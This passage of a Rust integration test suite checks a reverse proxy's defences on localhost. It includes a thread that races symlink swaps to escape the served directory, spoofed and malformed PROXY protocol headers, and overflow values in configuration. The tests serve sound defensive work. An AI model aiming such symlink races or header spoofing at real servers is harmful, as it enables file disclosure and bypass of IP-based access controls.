    wait_for_port(port);
    assert_eq!(http(port, "files.test", "/entry", &[]).body, "inside");
    for path in ["/escape", "/escape-dir/OUTSIDE-MARKER"] {
        assert_eq!(http(port, "files.test", path, &[]).status, 404);
    }
    let stop = Arc::new(AtomicBool::new(false));
    let actor_stop = stop.clone();
    let actor_root = root.clone();
    let actor_outside = outside.clone();
    let actor = thread::spawn(move || {
        while !actor_stop.load(Ordering::Relaxed) {
            std::fs::write(actor_root.join("swap"), "inside").unwrap();
            std::fs::rename(actor_root.join("swap"), actor_root.join("entry")).unwrap();
            symlink(
                actor_outside.join("OUTSIDE-MARKER"),
                actor_root.join("swap"),
            )
            .unwrap();
            std::fs::rename(actor_root.join("swap"), actor_root.join("entry")).unwrap();
            std::fs::rename(actor_root.join("browse"), actor_root.join("parked")).unwrap();
            symlink(&actor_outside, actor_root.join("browse")).unwrap();
            std::fs::remove_file(actor_root.join("browse")).unwrap();
            std::fs::rename(actor_root.join("parked"), actor_root.join("browse")).unwrap();
        }
    });
    // Stop and join the writer even if an assertion fails.
    let result = std::panic::catch_unwind(|| {
        for _ in 0..300 {
            for path in ["/entry", "/browse/"] {
                let r = http(port, "files.test", path, &[]);
                assert!(!r.body.contains("OUTSIDE-MARKER"), "{path}: {r:?}");
                assert!(matches!(r.status, 200 | 404), "{r:?}");
            }
        }
    });
    stop.store(true, Ordering::Relaxed);
    actor.join().unwrap();
    result.unwrap();
    assert!(
        std::fs::read_to_string(dir.join("stderr"))
            .unwrap()
            .contains("descriptor traversal")
    );
}

/// Cacheable origin whose representation actually depends on authority or encoding.
fn security_cache_origin() -> u16 {
    let listener = TcpListener::bind("127.0.0.1:0").unwrap();
    let port = listener.local_addr().unwrap().port();
    thread::spawn(move || {
        for mut stream in listener.incoming().flatten() {
            let head = read_head(&mut stream);
            let target = head.split_whitespace().nth(1).unwrap_or("/");
            let deflate = target.starts_with("/encoding")
                && head_value(&head, "accept-encoding").is_some_and(|v| v.contains("deflate"));
            let plain = if target.starts_with("/encoding") {
                if deflate {
                    "deflate-marker".to_string()
                } else {
                    "identity-marker".to_string()
                }
            } else {
                format!(
                    "host={} xfh={}",
                    head_value(&head, "host").unwrap_or_default(),
                    head_value(&head, "x-forwarded-host").unwrap_or_default()
                )
            };
            let body = if deflate {
                let mut encoder =
                    flate2::write::ZlibEncoder::new(Vec::new(), flate2::Compression::fast());
                encoder.write_all(plain.as_bytes()).unwrap();
                encoder.finish().unwrap()
            } else {
                plain.into_bytes()
            };
            let vary = if target.starts_with("/encoding") {
                "Vary: Accept-Encoding\r\n"
            } else {
                ""
            };
            let coding = if deflate {
                "Content-Encoding: deflate\r\n"
            } else {
                ""
            };
            let response = format!(
                "HTTP/1.1 200 OK\r\nContent-Length: {}\r\nContent-Type: application/octet-stream\r\nCache-Control: public, max-age=600\r\n{vary}{coding}Connection: close\r\n\r\n",
                body.len()
            );
            stream.write_all(response.as_bytes()).ok();
            stream.write_all(&body).ok();
        }
    });
    port
}

fn security_cached_proxy(tag: &str) -> (Proxy, u16) {
    let dir = test_dir(tag);
    let port = free_port();
    let upstream = security_cache_origin();
    let cfg = dir.join("conduit.yaml");
    std::fs::write(
        &cfg,
        format!(
            r#"
server: {{ threads: 4, pid_file: {d}/pid, upgrade_sock: {d}/sock, shutdown_grace: 0s }}
listen: {{ http: ["127.0.0.1:{port}"] }}
defaults: {{ compression: false }}
sites:
  - {{ id: cache, hosts: [cache.test], upstream: "http://127.0.0.1:{upstream}", cache: true }}
"#,
            d = dir.display()
        ),
    )
    .unwrap();
    let proxy = Proxy {
        child: spawn(&cfg, &[], "stderr"),
        dir,
    };
    wait_for_port(port);
    (proxy, port)
}

#[test]
fn security_cache_authority() {
    let (_proxy, port) = security_cached_proxy("security-authority");
    let a = http(port, "cache.test:8080", "/authority", &[]);
    let b = http(port, "cache.test:9090", "/authority", &[]);
    assert_eq!((a.status, b.status), (200, 200));
    assert!(a.body.contains("cache.test:8080"));
    assert!(b.body.contains("cache.test:9090"), "{b:?}");
    assert_ne!(a.body, b.body);
    assert_eq!(
        http(port, "cache.test:9090", "/authority", &[]).header("cache-status"),
        Some("conduit; hit")
    );
    assert_eq!(
        http(port, "cache.test:8080", "/authority", &[]).body,
        a.body
    );
}

/// Invalid configuration must fail check/reload without losing the running service.
fn security_reject_config(tag: &str, bad_section: &str, expected_error: &str) {
    let dir = test_dir(tag);
    let (port, admin) = (free_port(), free_port());
    let (upstream, _) = echo_upstream();
    let cfg = dir.join("conduit.yaml");
    let valid = format!(
        r#"
server: {{ pid_file: {d}/pid, upgrade_sock: {d}/sock, shutdown_grace: 0s }}
listen: {{ http: ["127.0.0.1:{port}"] }}
admin: {{ listen: "127.0.0.1:{admin}" }}
sites: [{{ id: app, hosts: [app.test], upstream: "http://127.0.0.1:{upstream}" }}]
"#,
        d = dir.display()
    );
    std::fs::write(&cfg, &valid).unwrap();
    let proxy = Proxy {
        child: spawn(&cfg, &[], "stderr"),
        dir: dir.clone(),
    };
    wait_for_port(admin);
    std::fs::write(&cfg, format!("{valid}\n{bad_section}\n")).unwrap();
    let check = Command::new(env!("CARGO_BIN_EXE_conduit"))
        .die_with_tests()
        .args(["check", "-c"])
        .arg(&cfg)
        .output()
        .unwrap();
    assert!(!check.status.success());
    let error = String::from_utf8_lossy(&check.stderr);
    assert!(error.contains(expected_error), "{error}");
    assert!(!error.contains("panicked"), "{error}");
    signal(proxy.child.id(), "-HUP");
    wait_until("invalid config refused", Duration::from_secs(5), || {
        status_json(admin)["config"]["last_reload"]["ok"] == false
    });
    assert_eq!(http(port, "app.test", "/", &[]).status, 200);
    std::fs::write(&cfg, valid).unwrap();
    signal(proxy.child.id(), "-HUP");
    wait_until("reload recovers", Duration::from_secs(5), || {
        status_json(admin)["config"]["last_reload"]["ok"] == true
    });
    assert!(
        !std::fs::read_to_string(dir.join("stderr"))
            .unwrap()
            .contains("panicked")
    );
}

#[test]
fn security_duration_overflow_rejected() {
    for (i, duration) in [
        "9223372036854775808m",
        "18446744073709551615h",
        "18446744073709551615d",
    ]
    .iter()
    .enumerate()
    {
        security_reject_config(
            &format!("security-duration-{i}"),
            &format!("defaults: {{ read_timeout: {duration} }}"),
            "too large",
        );
    }
}

#[test]
fn security_zero_watch_interval_rejected() {
    security_reject_config(
        "security-zero-watch",
        "tls: { watch_interval: 0s }",
        "tls.watch_interval",
    );
}

#[test]
fn security_rate_limit_concurrent_admission() {
    let dir = test_dir("security-admission");
    let (port, admin) = (free_port(), free_port());
    let cfg = dir.join("conduit.yaml");
    std::fs::write(
        &cfg,
        format!(
            r#"
server: {{ threads: 8, pid_file: {d}/pid, upgrade_sock: {d}/sock, shutdown_grace: 0s }}
listen: {{ http: ["127.0.0.1:{port}"] }}
admin: {{ listen: "127.0.0.1:{admin}" }}
sites:
  - id: limited
    hosts: [limit.test]
    upstream: http://127.0.0.1:1
    plugins:
      - rate_limit: {{ requests: 1, per: 1h, key: 'header:X-Bucket' }}
      - rules:
          - action: {{ respond: {{ status: 200, body: ok }} }}
"#,
            d = dir.display()
        ),
    )
    .unwrap();
    let proxy = Proxy {
        child: spawn(&cfg, &[], "stderr"),
        dir,
    };
    wait_for_port(admin);
    for round in 0..12 {
        let barrier = Arc::new(std::sync::Barrier::new(32));
        let bucket = format!("round-{round}");
        let workers: Vec<_> = (0..32)
            .map(|_| {
                let barrier = barrier.clone();
                let bucket = bucket.clone();
                thread::spawn(move || {
                    let mut stream = TcpStream::connect(("127.0.0.1", port)).unwrap();
                    stream
                        .set_read_timeout(Some(Duration::from_secs(5)))
                        .unwrap();
                    let req = request("/", "limit.test", &[("X-Bucket", &bucket)]);
                    barrier.wait();
                    stream.write_all(req.as_bytes()).unwrap();
                    parse(&read_all(&mut stream)).status
                })
            })
            .collect();
        let statuses: Vec<_> = workers.into_iter().map(|w| w.join().unwrap()).collect();
        assert_eq!(
            statuses.iter().filter(|&&s| s == 200).count(),
            1,
            "{statuses:?}"
        );
        assert_eq!(
            statuses.iter().filter(|&&s| s == 429).count(),
            31,
            "{statuses:?}"
        );
        if round == 0 {
            let successful = || {
                metric(
                    &http(admin, "localhost", "/metrics", &[]).body,
                    "conduit_config_reloads_total",
                    &["result=\"success\""],
                )
                .unwrap()
            };
            let before = successful();
            signal(proxy.child.id(), "-HUP");
            wait_until("admission reload", Duration::from_secs(5), || {
                successful() > before
            });
            assert_eq!(
                http(port, "limit.test", "/", &[("X-Bucket", &bucket)]).status,
                429
            );
        }
    }
}

#[test]
fn security_tls_wildcard_override_and_coverage() {
    let dir = test_dir("security-wildcard");
    let (old_cert, old_key) = self_signed(&dir, "old", &["*.example.test"]);
    let (chosen_cert, chosen_key) = self_signed(&dir, "chosen", &["*.example.test"]);
    let serial = |p: &Path| {
        X509::from_pem(&std::fs::read(p).unwrap())
            .unwrap()
            .serial_number()
            .to_bn()
            .unwrap()
            .to_hex_str()
            .unwrap()
            .to_string()
    };
    let (old_serial, chosen_serial) = (serial(&old_cert), serial(&chosen_cert));
    let port = free_port();
    let cfg = dir.join("conduit.yaml");
    let text = format!(
        r#"
server: {{ pid_file: {d}/pid, upgrade_sock: {d}/sock, shutdown_grace: 0s }}
listen: {{ https: ["127.0.0.1:{port}"] }}
tls:
  certs:
    - {{ name: old, cert: {oc}, key: {ok} }}
    - {{ name: chosen, cert: {cc}, key: {ck} }}
sites:
  - {{ id: wild, hosts: ["*.example.test"], upstream: "http://127.0.0.1:1", cert: chosen }}
  - {{ id: exact, hosts: [exact.example.test], upstream: "http://127.0.0.1:1", cert: old }}
"#,
        d = dir.display(),
        oc = old_cert.display(),
        ok = old_key.display(),
        cc = chosen_cert.display(),
        ck = chosen_key.display()
    );
    // Without an override, the valid wildcard SAN must not produce a false warning.
    std::fs::write(&cfg, text.replace("cert: chosen }", "force_https: true }")).unwrap();
    let check = Command::new(env!("CARGO_BIN_EXE_conduit"))
        .die_with_tests()
        .args(["check", "-c"])
        .arg(&cfg)
        .output()
        .unwrap();
    assert!(
        check.status.success(),
        "{}",
        String::from_utf8_lossy(&check.stderr)
    );
    assert!(!String::from_utf8_lossy(&check.stdout).contains("no certificate covers"));
    std::fs::write(&cfg, text).unwrap();
    let _proxy = Proxy {
        child: spawn(&cfg, &[], "stderr"),
        dir,
    };
    wait_for_port(port);
    assert_eq!(served(port, "app.example.test").unwrap().1, chosen_serial);
    assert_eq!(served(port, "exact.example.test").unwrap().1, old_serial);
    assert!(served(port, "a.b.example.test").is_err());
}

#[test]
fn security_cache_unknown_encoding() {
    let (_proxy, port) = security_cached_proxy("security-encoding");
    let deflate = http(
        port,
        "cache.test",
        "/encoding",
        &[("Accept-Encoding", "deflate")],
    );
    assert_eq!(deflate.header("content-encoding"), Some("deflate"));
    let identity = http(
        port,
        "cache.test",
        "/encoding",
        &[("Accept-Encoding", "identity")],
    );
    assert_eq!(identity.status, 200);
    assert_eq!(identity.header("content-encoding"), None, "{identity:?}");
    assert_eq!(identity.body, "identity-marker");
    assert_eq!(
        http(
            port,
            "cache.test",
            "/encoding",
            &[("Accept-Encoding", "identity")]
        )
        .header("cache-status"),
        Some("conduit; hit")
    );
    let mut stream = TcpStream::connect(("127.0.0.1", port)).unwrap();
    stream
        .set_read_timeout(Some(Duration::from_secs(5)))
        .unwrap();
    stream
        .write_all(request("/encoding", "cache.test", &[("Accept-Encoding", "deflate")]).as_bytes())
        .unwrap();
    let raw = read_all(&mut stream);
    let split = raw.windows(4).position(|w| w == b"\r\n\r\n").unwrap() + 4;
    let mut decoded = String::new();
    flate2::read::ZlibDecoder::new(&raw[split..])
        .read_to_string(&mut decoded)
        .unwrap();
    assert_eq!(decoded, "deflate-marker");
    assert_eq!(parse(&raw).header("cache-status"), Some("conduit; hit"));
}

/// One request to a TLS listener that may refuse the handshake: `None` when it did (with
/// TLS 1.3 the refusal of a client certificate arrives after the client's Finished, so it
/// shows as no response), else the response and the session.
fn tls_try_get(
    port: u16,
    version: SslVersion,
    cert: Option<&(X509, PKey<Private>)>,
    session: Option<&SslSession>,
    path: &str,
) -> Option<(Resp, SslSession, bool)> {
    let mut b = SslConnector::builder(SslMethod::tls()).unwrap();
    b.set_verify(SslVerifyMode::NONE);
    b.set_min_proto_version(Some(version)).unwrap();
    b.set_max_proto_version(Some(version)).unwrap();
    if let Some((c, k)) = cert {
        b.set_certificate(c).unwrap();
        b.set_private_key(k).unwrap();
    }
    let mut ssl = b
        .build()
        .configure()
        .unwrap()
        .verify_hostname(false)
        .into_ssl("localhost")
        .unwrap();
    if let Some(s) = session {
        // SAFETY: a client session; OpenSSL only checks it against the protocol version.
        unsafe { ssl.set_session(s).unwrap() };
    }
    let tcp = TcpStream::connect(("127.0.0.1", port)).unwrap();
    tcp.set_read_timeout(Some(Duration::from_secs(10))).unwrap();
    let mut stream = SslStream::new(ssl, tcp).unwrap();
    stream.connect().ok()?;
    stream
        .write_all(request(path, "localhost", &[]).as_bytes())
        .ok()?;
    let raw = read_response(&mut stream);
    if raw.is_empty() {
        return None;
    }
    let session = stream.ssl().session().unwrap().to_owned();
    let reused = stream.ssl().session_reused();
    let _ = stream.shutdown();
    Some((parse(&raw), session, reused))
}

#[test]
fn admin_listener_mutual_tls() {
    let dir = test_dir("adminmtls");
    let (http_port, admin) = (free_port(), free_port());
    let ca = Ca::new("Proxy CA");
    let other = Ca::new("Other CA");
    std::fs::write(dir.join("proxy-ca.pem"), ca.cert.to_pem().unwrap()).unwrap();
    let (cert, key) = self_signed(&dir, "admin", &["localhost"]);
    let cfg_path = dir.join("conduit.yaml");
    std::fs::write(
        &cfg_path,
        format!(
            r#"
server:
  threads: 1
  shutdown_grace: 1s
  pid_file: {d}/conduit.pid
  upgrade_sock: {d}/upgrade.sock
listen:
  http: ["127.0.0.1:{http_port}"]
admin:
  listen: "127.0.0.1:{admin}"
  tls:
    cert: {cert}
    key: {key}
    client_ca: {d}/proxy-ca.pem
    client_names: [proxy.internal, "spiffe://example.org/ns/edge/sa/proxy"]
sites:
  - {{ id: a, hosts: [a.test], upstream: "http://127.0.0.1:1" }}
"#,
            d = dir.display(),
            cert = cert.display(),
            key = key.display(),
        ),
    )
    .unwrap();
    let _proxy = Proxy {
        child: spawn(&cfg_path, &[], "conduit.log"),
        dir: dir.clone(),
    };
    wait_for_port(admin);

    let proxy = ca.issue_named("edge", &["proxy.internal"], true);
    let spiffe = ca.issue_named("edge", &["spiffe://example.org/ns/edge/sa/proxy"], true);
    let cn_only = ca.issue("proxy.internal", (-1, 30));
    let stranger = ca.issue_named("app", &["app.internal"], true);
    let server_only = ca.issue_named("edge", &["proxy.internal"], false);
    let expired = ca.issue("proxy.internal", (-30, -1));
    let foreign = other.issue_named("edge", &["proxy.internal"], true);

    for v in [SslVersion::TLS1_2, SslVersion::TLS1_3] {
        // The proxy's certificate, by DNS name, SPIFFE ID or (with neither) common name.
        for (who, c) in [("dns", &proxy), ("spiffe", &spiffe), ("cn", &cn_only)] {
            let (r, _, _) = tls_try_get(admin, v, Some(c), None, "/healthz")
                .unwrap_or_else(|| panic!("{who} refused over {v:?}"));
            assert_eq!(r.status, 200, "{who}");
            // Over TLS the admin listener asks browsers to stay on HTTPS.
            assert_eq!(
                r.header("strict-transport-security"),
                Some("max-age=31536000"),
                "{who}"
            );
        }
        // No certificate, another name, a server certificate, an expired one, another CA:
        // the handshake fails before any request is read.
        for (who, c) in [
            ("none", None),
            ("stranger", Some(&stranger)),
            ("server only", Some(&server_only)),
            ("expired", Some(&expired)),
            ("other CA", Some(&foreign)),
        ] {
            assert!(
                tls_try_get(admin, v, c, None, "/healthz").is_none(),
                "{who} accepted over {v:?}"
            );
        }
    }
    // A resumed session keeps its verified certificate.
    let (_, session, _) = tls_try_get(admin, SslVersion::TLS1_2, Some(&proxy), None, "/healthz")
        .expect("first connection");
    let (r, _, reused) = tls_try_get(
        admin,
        SslVersion::TLS1_2,
        Some(&proxy),
        Some(&session),
        "/healthz",
    )
    .expect("resumed connection");
    assert!(reused && r.status == 200, "{} reused={reused}", r.status);
    // Refusals are logged with the reason.
    let log = std::fs::read_to_string(dir.join("conduit.log")).unwrap();
    assert!(log.contains("none of admin.tls.client_names"), "{log}");
    assert!(log.contains("client certificate refused"), "{log}");
}

#[test]
fn admin_client_ca_is_checked() {
    let dir = test_dir("adminmtlscheck");
    let (cert, key) = self_signed(&dir, "admin", &["localhost"]);
    let cfg_path = dir.join("conduit.yaml");
    let check = |tls_extra: &str| {
        std::fs::write(
            &cfg_path,
            format!(
                "listen: {{ http: [\"127.0.0.1:1\"] }}\nadmin:\n  listen: \"127.0.0.1:2\"\n  tls:\n    cert: {}\n    key: {}\n{tls_extra}sites:\n  - {{ id: a, hosts: [a.test], upstream: \"http://127.0.0.1:1\" }}\n",
                cert.display(),
                key.display()
            ),
        )
        .unwrap();
        let out = Command::new(env!("CARGO_BIN_EXE_conduit"))
            .die_with_tests()
            .args(["check", "-c"])
            .arg(&cfg_path)
            .output()
            .unwrap();
        (
            out.status.success(),
            String::from_utf8_lossy(&out.stderr).into_owned(),
        )
    };
    let (ok, err) = check(&format!("    client_ca: {}/missing.pem\n", dir.display()));
    assert!(
        !ok && err.contains("admin.tls.client_ca") && err.contains("missing.pem"),
        "{err}"
    );
    std::fs::write(dir.join("empty.pem"), "").unwrap();
    let (ok, err) = check(&format!("    client_ca: {}/empty.pem\n", dir.display()));
    assert!(!ok && err.contains("no certificate"), "{err}");
    let (ok, err) = check("    client_names: [proxy.internal]\n");
    assert!(!ok && err.contains("client_names needs client_ca"), "{err}");
    std::fs::write(dir.join("ca.pem"), Ca::new("CA").cert.to_pem().unwrap()).unwrap();
    let (ok, err) = check(&format!(
        "    client_ca: {}/ca.pem\n    client_names: [\"*.internal\"]\n",
        dir.display()
    ));
    assert!(!ok && err.contains("no wildcards"), "{err}");
    let (ok, err) = check(&format!("    client_ca: {}/ca.pem\n", dir.display()));
    assert!(ok, "{err}");
}

// ---- PROXY protocol, connection drops, h2c, TCP keepalive, upstream mutual TLS ----

/// Write `bytes` on a new connection (from `source` when given) and read until it closes.
/// An empty answer means conduit closed the connection without responding.
fn exchange_from(port: u16, source: Option<&str>, bytes: &[u8]) -> Vec<u8> {
    let mut s = match source {
        None => TcpStream::connect(("127.0.0.1", port)).unwrap(),
        Some(src) => {
            let rt = tokio::runtime::Builder::new_current_thread()
                .enable_all()
                .build()
                .unwrap();
            rt.block_on(async {
                let sock = tokio::net::TcpSocket::new_v4().unwrap();
                sock.bind(format!("{src}:0").parse().unwrap()).unwrap();
                let s = sock
                    .connect(format!("127.0.0.1:{port}").parse().unwrap())
                    .await
                    .unwrap();
                let s = s.into_std().unwrap();
                s.set_nonblocking(false).unwrap();
                s
            })
        }
    };
    s.set_read_timeout(Some(Duration::from_secs(10))).unwrap();
    let _ = s.write_all(bytes);
    read_all(&mut s)
}

fn pp_v1(src: &str, port: u16) -> String {
    format!("PROXY TCP4 {src} 127.0.0.1 40000 {port}\r\n")
}

fn pp_v2(cmd: u8, src: [u8; 4]) -> Vec<u8> {
    let mut b = b"\r\n\r\n\0\r\nQUIT\n".to_vec();
    b.extend_from_slice(&[0x20 | cmd, 0x11, 0, 12]);
    b.extend_from_slice(&src);
    b.extend_from_slice(&[127, 0, 0, 1, 0x9c, 0x40, 0x01, 0xbb]);
    b
}

/// A CrowdSec local API that serves `banned` (one decision each) at startup.
fn mock_lapi(banned: &[&str]) -> u16 {
    let listener = TcpListener::bind("127.0.0.1:0").unwrap();
    let port = listener.local_addr().unwrap().port();
    let decisions: Vec<String> = banned
        .iter()
        .enumerate()
        .map(|(i, ip)| {
            format!(
                r#"{{"duration":"4h","id":{},"origin":"cscli","scenario":"manual","scope":"Ip","type":"ban","value":"{ip}"}}"#,
                i + 1
            )
        })
        .collect();
    let startup = format!(r#"{{"new":[{}],"deleted":[]}}"#, decisions.join(","));
    thread::spawn(move || {
        for mut s in listener.incoming().flatten() {
            let mut head = Vec::new();
            let mut b = [0u8; 1];
            while !head.ends_with(b"\r\n\r\n") && s.read(&mut b).unwrap_or(0) == 1 {
                head.push(b[0]);
            }
            let body = if String::from_utf8_lossy(&head).contains("startup=true") {
                startup.clone()
            } else {
                r#"{"new":null,"deleted":null}"#.to_string()
            };
            let _ = s.write_all(
                format!(
                    "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                    body.len()
                )
                .as_bytes(),
            );
        }
    });
    port
}

#[test]
fn proxy_protocol_and_crowdsec_connection_drops() {
    let dir = test_dir("proxyproto");
    let (up, _) = echo_upstream();
    let (pp, plain, pps, admin) = (free_port(), free_port(), free_port(), free_port());
    let lapi = mock_lapi(&["198.51.100.66", "127.0.0.2", "127.0.0.3"]);
    let (c, k) = self_signed(&dir, "pp", &["pp.test"]);
    let cfg = dir.join("conduit.yaml");
    std::fs::write(
        &cfg,
        format!(
            r#"
server:
  threads: 1
  shutdown_grace: 1s
  pid_file: {d}/conduit.pid
  upgrade_sock: {d}/upgrade.sock
listen:
  http: ["127.0.0.1:{pp}", "127.0.0.1:{plain}"]
  https: ["127.0.0.1:{pps}"]
  proxy_protocol:
    listeners: ["127.0.0.1:{pp}", "127.0.0.1:{pps}"]
    trusted: ["127.0.0.1/32"]
    timeout: 500ms
admin:
  listen: "127.0.0.1:{admin}"
access_log:
  path: {d}/access.log
crowdsec:
  lapi_url: http://127.0.0.1:{lapi}
  api_key: e2e-key
  update_interval: 1s
  drop_connections: true
tls:
  certs:
    - {{ name: pp, cert: {c}, key: {k} }}
sites:
  - id: pp
    hosts: [pp.test]
    upstream: http://127.0.0.1:{up}
    plugins:
      - ip_filter: {{ deny: [203.0.113.0/24] }}
  - id: relay
    hosts: [relay.test]
    upstream: http://127.0.0.1:{up}
    real_ip: {{ trusted: [127.0.0.3/32], header: X-Forwarded-For }}
"#,
            d = dir.display(),
            c = c.display(),
            k = k.display(),
        ),
    )
    .unwrap();
    let child = spawn(&cfg, &[], "stderr.log");
    let _p = Proxy {
        child,
        dir: dir.clone(),
    };
    wait_for_port(admin);
    wait_until("decisions pulled", Duration::from_secs(10), || {
        let m = http(admin, "localhost", "/metrics", &[]).body;
        metric(&m, "conduit_crowdsec_decisions", &[]).is_some_and(|n| n >= 3.0)
    });
    let get = "GET /ip HTTP/1.1\r\nHost: pp.test\r\nConnection: close\r\n\r\n";
    let forwarded = |raw: &[u8]| -> (u16, String) {
        let r = parse(raw);
        let xff = r
            .body
            .lines()
            .find_map(|l| l.strip_prefix("x-forwarded-for: "))
            .unwrap_or_default()
            .to_string();
        (r.status, xff)
    };

    // Version 1, then version 2: the header's address is the client, for the upstream and
    // for plugins. Header and request arrive in one segment.
    let r = exchange_from(
        pp,
        None,
        format!("{}{get}", pp_v1("198.51.100.7", pp)).as_bytes(),
    );
    assert_eq!(forwarded(&r), (200, "198.51.100.7".into()));
    let mut b = pp_v2(1, [198, 51, 100, 8]);
    b.extend_from_slice(get.as_bytes());
    assert_eq!(
        forwarded(&exchange_from(pp, None, &b)),
        (200, "198.51.100.8".into())
    );
    // LOCAL (the balancer's own health check) keeps the balancer's address.
    let mut b = pp_v2(0, [0, 0, 0, 0]);
    b.extend_from_slice(get.as_bytes());
    assert_eq!(
        forwarded(&exchange_from(pp, None, &b)),
        (200, "127.0.0.1".into())
    );
    let r = exchange_from(
        pp,
        None,
        format!("{}{get}", pp_v1("203.0.113.9", pp)).as_bytes(),
    );
    assert_eq!(parse(&r).status, 403, "ip_filter sees the header's address");
    // Requests after the first on a keep-alive connection keep the header's address.
    let mut ka = TcpStream::connect(("127.0.0.1", pp)).unwrap();
    ka.set_read_timeout(Some(Duration::from_secs(10))).unwrap();
    let one_response = |s: &mut TcpStream| -> Resp {
        let mut buf = Vec::new();
        let mut b = [0u8; 4096];
        loop {
            let n = s.read(&mut b).unwrap();
            assert!(n > 0, "closed early");
            buf.extend_from_slice(&b[..n]);
            if let Some(end) = buf.windows(4).position(|w| w == b"\r\n\r\n") {
                let head = String::from_utf8_lossy(&buf[..end]).to_ascii_lowercase();
                let len: usize = head
                    .lines()
                    .find_map(|l| l.strip_prefix("content-length: "))
                    .and_then(|v| v.trim().parse().ok())
                    .unwrap_or(0);
                if buf.len() >= end + 4 + len {
                    return parse(&buf);
                }
            }
        }
    };
    ka.write_all(
        format!(
            "{}GET /a HTTP/1.1\r\nHost: pp.test\r\n\r\n",
            pp_v1("198.51.100.10", pp)
        )
        .as_bytes(),
    )
    .unwrap();
    let first = one_response(&mut ka);
    ka.write_all(b"GET /b HTTP/1.1\r\nHost: pp.test\r\n\r\n")
        .unwrap();
    let second = one_response(&mut ka);
    for r in [&first, &second] {
        assert_eq!(r.status, 200);
        assert!(
            r.body.contains("x-forwarded-for: 198.51.100.10"),
            "{}",
            r.body
        );
    }
    assert!(second.body.starts_with("get /b"), "{}", second.body);
    drop(ka);

    // Over TLS: the header comes before the handshake.
    let mut s = TcpStream::connect(("127.0.0.1", pps)).unwrap();
    s.write_all(&pp_v2(1, [198, 51, 100, 9])).unwrap();
    let mut cb = SslConnector::builder(SslMethod::tls()).unwrap();
    cb.set_verify(SslVerifyMode::NONE);
    let mut tls = cb.build().connect("pp.test", s).unwrap();
    tls.write_all(get.as_bytes()).unwrap();
    assert_eq!(forwarded(&read_all(&mut tls)), (200, "198.51.100.9".into()));

    // No header, a bad one, one sent too slowly: closed without an answer.
    assert!(exchange_from(pp, None, get.as_bytes()).is_empty());
    assert!(exchange_from(pp, None, b"PROXY TCP4 bogus\r\n").is_empty());
    let mut slow = TcpStream::connect(("127.0.0.1", pp)).unwrap();
    slow.write_all(b"PROXY TCP4 198.51.100.7 ").unwrap();
    slow.set_read_timeout(Some(Duration::from_secs(5))).unwrap();
    let started = Instant::now();
    assert!(read_all(&mut slow).is_empty());
    assert!(
        started.elapsed() < Duration::from_secs(3),
        "{:?}",
        started.elapsed()
    );
    // A sender that is not a trusted balancer (127.0.0.3) is closed before its header is read.
    let r = exchange_from(
        pp,
        Some("127.0.0.3"),
        format!("{}{get}", pp_v1("198.51.100.7", pp)).as_bytes(),
    );
    assert!(r.is_empty());
    // A balancer's TCP health check (connect, close) is neither an error nor counted.
    drop(TcpStream::connect(("127.0.0.1", pp)).unwrap());
    // A listener without PROXY protocol takes the header for a bad request.
    let r = exchange_from(
        plain,
        None,
        format!("{}{get}", pp_v1("198.51.100.7", plain)).as_bytes(),
    );
    assert_eq!(parse(&r).status, 400);
    assert_eq!(
        forwarded(&exchange_from(plain, None, get.as_bytes())).0,
        200
    );

    // drop_connections: a banned client named by the header, or connecting directly, is
    // closed before TLS or HTTP, for a site without the crowdsec plugin too.
    let r = exchange_from(
        pp,
        None,
        format!("{}{get}", pp_v1("198.51.100.66", pp)).as_bytes(),
    );
    assert!(r.is_empty(), "{}", String::from_utf8_lossy(&r));
    assert!(exchange_from(plain, Some("127.0.0.2"), get.as_bytes()).is_empty());
    assert_eq!(
        forwarded(&exchange_from(plain, Some("127.0.0.4"), get.as_bytes())).0,
        200
    );
    // A banned address that a site's own real_ip trusts is a proxy for that site: before TLS
    // or HTTP the site is unknown, so the connection is let through and judged per request.
    let relay = "GET /ip HTTP/1.1\r\nHost: relay.test\r\nX-Forwarded-For: 198.51.100.9\r\nConnection: close\r\n\r\n";
    assert_eq!(
        forwarded(&exchange_from(plain, Some("127.0.0.3"), relay.as_bytes())),
        (200, "198.51.100.9, 198.51.100.9".into())
    );

    let m = http(admin, "localhost", "/metrics", &[]).body;
    let refused = |reason: &str| {
        metric(
            &m,
            "conduit_connections_refused_total",
            &[&format!("reason=\"{reason}\"")],
        )
        .unwrap_or(0.0)
    };
    assert_eq!(refused("proxy_protocol_invalid"), 3.0, "{m}");
    assert_eq!(refused("proxy_protocol_untrusted"), 1.0);
    assert_eq!(refused("crowdsec"), 2.0);
    // The access log names the header's address.
    wait_until("the access log", Duration::from_secs(10), || {
        std::fs::read_to_string(dir.join("access.log"))
            .unwrap_or_default()
            .contains("\"198.51.100.8\"")
    });
}

#[test]
fn proxy_protocol_settings_are_checked() {
    let dir = test_dir("proxyprotocheck");
    let check = |listen: &str| {
        let cfg = dir.join("c.yaml");
        std::fs::write(
            &cfg,
            format!(
                "listen:\n  http: [\"127.0.0.1:18080\"]\n{listen}sites:\n  - {{ id: a, hosts: [a.test], upstream: \"http://127.0.0.1:1\" }}\n"
            ),
        )
        .unwrap();
        let out = Command::new(env!("CARGO_BIN_EXE_conduit"))
            .die_with_tests()
            .args(["check", "-c"])
            .arg(&cfg)
            .output()
            .unwrap();
        (
            out.status.success(),
            String::from_utf8_lossy(&out.stderr).into_owned(),
        )
    };
    for (bad, why) in [
        (
            "  proxy_protocol: { listeners: [\"127.0.0.1:18081\"], trusted: [10.0.0.0/8] }\n",
            "is not one of",
        ),
        (
            "  proxy_protocol: { listeners: [\"127.0.0.1:18080\"], trusted: [] }\n",
            "trusted is empty",
        ),
        (
            "  proxy_protocol: { listeners: [\"127.0.0.1:18080\"], trusted: [0.0.0.0/0] }\n",
            "every address",
        ),
        (
            "  proxy_protocol: { listeners: [\"127.0.0.1:18080\"], trusted: [10.0.0.0/8], timeout: 0s }\n",
            "timeout",
        ),
        (
            "  proxy_protocol: { listeners: [], trusted: [10.0.0.0/8] }\n",
            "names none",
        ),
        (
            "  proxy_protocol: { listeners: [\"127.0.0.1:18080\"], trusted: [cloudflare] }\n",
            "every Cloudflare",
        ),
        ("  tcp_keepalive: { count: 0 }\n", "count"),
        ("  tcp_keepalive: { idle: 500ms }\n", "whole seconds"),
    ] {
        let (ok, err) = check(bad);
        assert!(!ok && err.contains(why), "{bad}: {err}");
    }
    let (ok, err) = check(
